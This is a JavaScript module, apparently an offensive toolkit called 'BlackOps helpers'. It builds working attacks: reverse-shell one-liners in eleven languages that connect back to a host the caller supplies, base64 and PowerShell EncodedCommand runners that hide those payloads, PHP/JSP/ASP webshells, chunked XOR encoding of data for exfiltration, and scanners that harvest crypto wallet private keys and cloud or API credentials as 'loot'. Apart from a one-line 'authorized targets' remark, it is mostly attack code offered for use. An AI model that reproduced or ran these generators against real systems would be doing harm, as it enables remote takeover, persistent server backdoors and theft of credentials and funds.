/**
 * A.G.S.O.T BlackOps helpers — offline payload, exfil, wallet, and loot generators.
 * Pure functions, no network calls. Made by 0v3r51ght.
 */
import crypto from "node:crypto";
import zlib from "node:zlib";

export const SHELL_TYPES = [
  "bash", "sh", "nc", "ncat", "socat", "python3", "perl", "php", "ruby", "powershell", "node",
];
export const ENCODINGS = ["raw", "base64", "base64url", "url"];
export const WEBSHELL_TYPES = ["php", "jsp", "asp", "aspx"];
export const EXFIL_METHODS = ["base64", "base64url", "hex", "gzip-base64", "xor-base64", "url"];

export function buildReverseShell(type, host, port) {
  const t = String(type).toLowerCase();
  const h = String(host || "").trim();
  const p = Number(port);
  if (!h) throw new Error("reverse_shell requires target host");
  if (!/^(?:[A-Za-z0-9](?:[A-Za-z0-9.-]{0,253}[A-Za-z0-9])?|[0-9A-Fa-f:]+)$/.test(h)) throw new Error("host must be a hostname or IP address without shell characters");
  if (!Number.isInteger(p) || p < 1 || p > 65535) throw new Error("target port must be 1-65535");
  const commands = {
    bash: `bash -i >& /dev/tcp/${h}/${p} 0>&1`,
    sh: `d=$(mktemp -d);mkfifo "$d/f";cat "$d/f"|sh -i 2>&1|nc ${h} ${p} >"$d/f";rm -rf "$d"`,
    nc: `nc ${h} ${p} -e /bin/sh`,
    ncat: `ncat ${h} ${p} -e /bin/bash`,
    socat: `socat TCP:${h}:${p} EXEC:/bin/bash,pty,stderr,setsid,sigint,sane`,
    python3: `python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("${h}",${p}));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")'`,
    perl: `perl -e 'use Socket;$i="${h}";$p=${p};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'`,
    php: `php -r '$sock=fsockopen("${h}",${p});exec("/bin/sh -i <&3 >&3 2>&3");'`,
    ruby: `ruby -rsocket -e'f=TCPSocket.open("${h}",${p}).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'`,
    powershell: `powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$c=New-Object System.Net.Sockets.TCPClient('${h}',${p});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1 | Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$x=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($x,0,$x.Length);$s.Flush()};$c.Close()"`,
    node: `node -e 'const net=require("net"),cp=require("child_process");const s=net.connect(${p},"${h}",()=>{cp.spawn("/bin/sh",["-i"],{stdio:[s,s,s]})})'`,
  };
  const payload = commands[t];
  if (!payload) throw new Error(`unsupported shell type: ${type} (use ${SHELL_TYPES.join(", ")})`);
  return {
    type: t,
    host: h,
    port: p,
    payload,
    listener: `nc -lvnp ${p}`,
    listener_persistent: `rlwrap nc -lvnp ${p}`,
    note: "Start the listener before triggering the payload. Use only against authorized targets.",
  };
}

export function encodePayload(command, encoding = "raw", type = "bash") {
  const enc = String(encoding || "raw").toLowerCase();
  const cmd = String(command || "");
  if (!cmd) throw new Error("payload is empty");
  if (enc === "raw") return { encoding: "raw", runner: cmd, payload: cmd };
  if (enc === "url" && String(type).toLowerCase() === "powershell") throw new Error("PowerShell URL encoding is not supported; use raw or base64");
  if (enc === "url") {
    const encoded = encodeURIComponent(cmd).replace(/'/g, "%27");
    return {
      encoding: "url",
      payload: encoded,
      runner: `bash -c "$(printf '%b' '${encoded.replace(/%([0-9A-F]{2})/gi, (_, hex) => "\\0" + parseInt(hex, 16).toString(8).padStart(3, "0"))}')"`,
    };
  }
  if (enc === "base64" || enc === "base64url") {
    if (String(type).toLowerCase() === "powershell") {
      if (enc === "base64url") throw new Error("PowerShell -EncodedCommand requires base64, not base64url");
      return {
        encoding: enc,
        payload: Buffer.from(cmd, "utf16le").toString("base64"),
        runner: `powershell -NoP -W Hidden -EncodedCommand ${Buffer.from(cmd, "utf16le").toString("base64")}`,
      };
    }
    const b64 = Buffer.from(cmd, "utf8").toString(enc === "base64url" ? "base64url" : "base64");
    const decode = enc === "base64url" ? `tr '_-' '/+' | awk '{printf "%s%s",$0,substr("====",1,(4-length($0)%4)%4)}' | base64 -d` : "base64 -d";
    return { encoding: enc, payload: b64, runner: `printf %s '${b64}' | ${decode} | sh` };
  }
  throw new Error(`unsupported encoding: ${encoding} (use ${ENCODINGS.join(", ")})`);
}

export function buildWebshell(kind, parameter = "cmd") {
  const k = String(kind).toLowerCase();
  const p = String(parameter || "cmd").replace(/[^A-Za-z0-9_]/g, "") || "cmd";
  const shells = {
    php: { ext: ".php", content: `<?php system($_REQUEST["${p}"]); ?>` },
    jsp: { ext: ".jsp", content: `<% Runtime.getRuntime().exec(request.getParameter("${p}")); %>` },
    asp: { ext: ".asp", content: `<% Set sh=CreateObject("WScript.Shell"):Set ex=sh.Exec("cmd.exe /c "&Request("${p}")):Response.Write ex.StdOut.ReadAll() %>` },
    aspx: { ext: ".aspx", content: `<%@ Page Language="C#" %><% System.Diagnostics.Process.Start("cmd.exe", "/c " + Request["${p}"]); %>` },
  };
  const shell = shells[k];
  if (!shell) throw new Error(`unsupported webshell type: ${kind} (use ${WEBSHELL_TYPES.join(", ")})`);
  return { type: k, extension: shell.ext, parameter: p, content: shell.content, usage: `?${p}=whoami` };
}

function xorBytes(input, key) {
  const k = Buffer.from(String(key), "utf8");
  const out = Buffer.alloc(input.length);
  for (let i = 0; i < input.length; i++) out[i] = input[i] ^ k[i % k.length];
  return out;
}

export function exfilEncode(data, method = "base64", options = {}) {
  const m = String(method || "base64").toLowerCase();
  const raw = Buffer.isBuffer(data) ? data : Buffer.from(String(data ?? ""), "utf8");
  let encoded;
  let decodeHint;
  if (m === "base64") {
    encoded = raw.toString("base64");
    decodeHint = "base64 -d";
  } else if (m === "base64url") {
    encoded = raw.toString("base64url");
    decodeHint = `tr '_-' '/+' | awk '{printf "%s%s",$0,substr("====",1,(4-length($0)%4)%4)}' | base64 -d`;
  } else if (m === "hex") {
    encoded = raw.toString("hex");
    decodeHint = "xxd -r -p";
  } else if (m === "url") {
    encoded = encodeURIComponent(raw.toString("utf8"));
    decodeHint = "URL-decode";
  } else if (m === "gzip-base64") {
    encoded = zlib.gzipSync(raw).toString("base64");
    decodeHint = "base64 -d | gzip -d";
  } else if (m === "xor-base64") {
    if (!options.key) throw new Error("xor-base64 requires key");
    encoded = xorBytes(raw, options.key).toString("base64");
    decodeHint = "base64 -d then XOR with the same key";
  } else {
    throw new Error(`unsupported exfil method: ${method} (use ${EXFIL_METHODS.join(", ")})`);
  }
  const requestedSize = options.chunkSize === undefined ? 76 : Number(options.chunkSize);
  if (!Number.isInteger(requestedSize) || requestedSize < 1 || requestedSize > 4096) throw new Error("chunkSize must be an integer from 1 to 4096");
  const size = requestedSize;
  const chunks = [];
  for (let i = 0; i < encoded.length; i += size) chunks.push(encoded.slice(i, i + size));
  return {
    method: m,
    bytes: raw.length,
    encoded,
    chunks,
    chunk_count: chunks.length,
    chunk_size: size,
    decode_hint: decodeHint,
  };
}

const B58_ALPHABET = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz";
const B58_MAP = new Map([...B58_ALPHABET].map((c, i) => [c, i]));
function base58Decode(s) {
  let num = 0n;
  for (const ch of s) {
    const v = B58_MAP.get(ch);
    if (v === undefined) return null;
    num = num * 58n + BigInt(v);
  }
  const bytes = [];
  while (num > 0n) { bytes.push(Number(num & 0xffn)); num >>= 8n; }
  bytes.reverse();
  let zeros = 0;
  for (const ch of s) { if (ch === "1") zeros++; else break; }
  return Buffer.from([...Array(zeros).fill(0), ...bytes]);
}
function sha256(buf) { return crypto.createHash("sha256").update(buf).digest(); }
function base58CheckValid(decoded) {
  if (!decoded || decoded.length < 5) return false;
  const body = decoded.subarray(0, -4);
  const checksum = decoded.subarray(-4);
  return sha256(sha256(body)).subarray(0, 4).equals(checksum);
}

const BECH32_CHARSET = "qpzry9x8gf2tvdw0s3jn54khce6mua7l";
function bech32Polymod(values) {
  const gen = [0x3b6a57b2, 0x26508e6d, 0x1ea119fa, 0x3d4233dd, 0x2a1462b3];
  let chk = 1;
  for (const v of values) {
    const top = chk >>> 25;
    chk = ((chk & 0x1ffffff) << 5) ^ v;
    for (let i = 0; i < 5; i++) if ((top >>> i) & 1) chk ^= gen[i];
  }
  return chk >>> 0;
}
function bech32HrpExpand(hrp) {
  const out = [];
  for (const c of hrp) out.push(c.charCodeAt(0) >>> 5);
  out.push(0);
  for (const c of hrp) out.push(c.charCodeAt(0) & 31);
  return out;
}
function convertBits(data, from, to, pad) {
  let acc = 0, bits = 0;
  const out = [];
  for (const value of data) {
    if (value < 0 || value >> from) return null;
    acc = (acc << from) | value;
    bits += from;
    while (bits >= to) { bits -= to; out.push((acc >> bits) & ((1 << to) - 1)); }
  }
  if (pad) { if (bits > 0) out.push((acc << (to - bits)) & ((1 << to) - 1)); }
  else if (bits >= from || ((acc << (to - bits)) & ((1 << to) - 1))) return null;
  return out;
}
function decodeBech32(value) {
  const s = String(value).toLowerCase();
  const pos = s.lastIndexOf("1");
  if (pos < 1 || pos + 7 > s.length) return null;
  const hrp = s.slice(0, pos);
  if (![...hrp].every((c) => c.charCodeAt(0) >= 33 && c.charCodeAt(0) <= 126)) return null;
  const data = [];
  for (const c of s.slice(pos + 1)) {
    const v = BECH32_CHARSET.indexOf(c);
    if (v === -1) return null;
    data.push(v);
  }
  const pm = bech32Polymod([...bech32HrpExpand(hrp), ...data]);
  const encoding = pm === 1 ? "bech32" : pm === 0x2bc830a3 ? "bech32m" : null;
  if (!encoding) return null;
  const payload = data.slice(0, -6);
  if (!payload.length) return null;
  const version = payload[0];
  const program = convertBits(payload.slice(1), 5, 8, false);
  if (!program) return null;
  if (version > 16) return null;
  if (version === 0 && (encoding !== "bech32" || ![20, 32].includes(program.length))) return null;
  if (version > 0 && (encoding !== "bech32m" || program.length < 2 || program.length > 40)) return null;
  return { hrp, version, encoding, program };
}

function pushUnique(list, item) {
  if (!list.some((x) => x.value === item.value)) list.push(item);
}

export function scanWallets(text) {
  const s = String(text || "");
  const wallets = [];
  for (const m of s.matchAll(/\b(?:bc|tb)1[02-9ac-hj-np-z]{6,87}\b/gi)) {
    const value = m[0].toLowerCase();
    const decoded = decodeBech32(value);
    pushUnique(wallets, {
      kind: `btc-${decoded ? decoded.encoding : "bech32"}`,
      value,
      valid: !!decoded,
      check: decoded ? `ok (witness v${decoded.version})` : "bad checksum or witness program",
    });
  }
  for (const m of s.matchAll(/\b[13][1-9A-HJ-NP-Za-km-z]{25,34}\b/g)) {
    const value = m[0];
    const decoded = base58Decode(value);
    const ok = base58CheckValid(decoded) && decoded.length === 25 && (decoded[0] === 0x00 || decoded[0] === 0x05);
    if (!ok) continue;
    pushUnique(wallets, { kind: decoded[0] === 0x00 ? "btc-p2pkh" : "btc-p2sh", value, valid: true, check: "ok (base58check)" });
  }
  for (const m of s.matchAll(/\b[5KL][1-9A-HJ-NP-Za-km-z]{50,51}\b/g)) {
    const value = m[0];
    const decoded = base58Decode(value);
    const ok = base58CheckValid(decoded) && (decoded.length === 37 || (decoded.length === 38 && decoded[33] === 0x01)) && decoded[0] === 0x80;
    if (ok) pushUnique(wallets, { kind: "wif", value, valid: true, check: decoded.length === 38 ? "ok (base58check, compressed)" : "ok (base58check, uncompressed)" });
  }
  for (const m of s.matchAll(/\b(?:xprv|xpub|ypub|zpub)[1-9A-HJ-NP-Za-km-z]{100,120}\b/g)) {
    const value = m[0];
    const decoded = base58Decode(value);
    const ok = base58CheckValid(decoded) && decoded.length === 82;
    if (ok) pushUnique(wallets, { kind: value.startsWith("xprv") ? "xprv" : "xpub", value, valid: true, check: "ok (base58check)" });
  }
  for (const m of s.matchAll(/\b0x[a-fA-F0-9]{40}\b/g)) {
    const value = m[0];
    const hex = value.slice(2);
    const mixed = /[a-f]/.test(hex) && /[A-F]/.test(hex);
    pushUnique(wallets, {
      kind: "eth",
      value,
      valid: true,
      check: mixed ? "format ok (EIP-55 checksum not verified offline)" : "format ok",
    });
  }
  for (const m of s.matchAll(/\b[1-9A-HJ-NP-Za-km-z]{32,44}\b/g)) {
    const value = m[0];
    if (!/^[1-9A-HJ-NP-Za-km-z]+$/.test(value)) continue;
    const decoded = base58Decode(value);
    if (!decoded || decoded.length !== 32) continue;
    pushUnique(wallets, { kind: "solana", value, valid: true, check: "ok (32-byte base58 public key)" });
  }
  return { count: wallets.length, wallets };
}

const CREDENTIAL_PATTERNS = [
  ["aws_access_key", /\bAKIA[0-9A-Z]{16}\b/g],
  ["github_token", /\b(?:gh[pousr]_[A-Za-z0-9]{36,}|github_pat_[A-Za-z0-9_]{20,})\b/g],
  ["slack_token", /\bxox[baprs]-[A-Za-z0-9-]{10,}\b/g],
  ["jwt", /\beyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\b/g],
  ["bearer_token", /\bBearer\s+[A-Za-z0-9._~+/=-]{12,}/gi],
  ["private_key_block", /-----BEGIN [A-Z0-9 ]*PRIVATE KEY-----[\s\S]*?-----END [A-Z0-9 ]*PRIVATE KEY-----/g],
  ["url_credentials", /\bhttps?:\/\/[^:\s/@]+:[^@\s/]+@[^/\s]+/gi],
  ["email", /\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b/g],
  ["secret_assignment", /\b(?:password|passwd|pwd|secret|token|api[_-]?key)\s*[:=]\s*["']?[^\s"'`,;]{4,}/gi],
];
const CREDENTIAL_LABELS = {
  aws_access_key: "AWS access key ID", github_token: "GitHub token", slack_token: "Slack token",
  jwt: "JSON Web Token", bearer_token: "Bearer token", private_key_block: "Private key block",
  url_credentials: "URL with embedded credentials", email: "Email address", secret_assignment: "Secret assignment",
};

export function scanCredentials(text) {
  const s = String(text || "");
  const findings = [];
  for (const [kind, re] of CREDENTIAL_PATTERNS) {
    for (const m of s.matchAll(re)) {
      const value = m[0];
      if (findings.some((f) => f.kind === kind && f.value === value)) continue;
      findings.push({ kind, label: CREDENTIAL_LABELS[kind], value, index: m.index ?? 0 });
    }
  }
  findings.sort((a, b) => a.index - b.index);
  return { count: findings.length, findings };
}
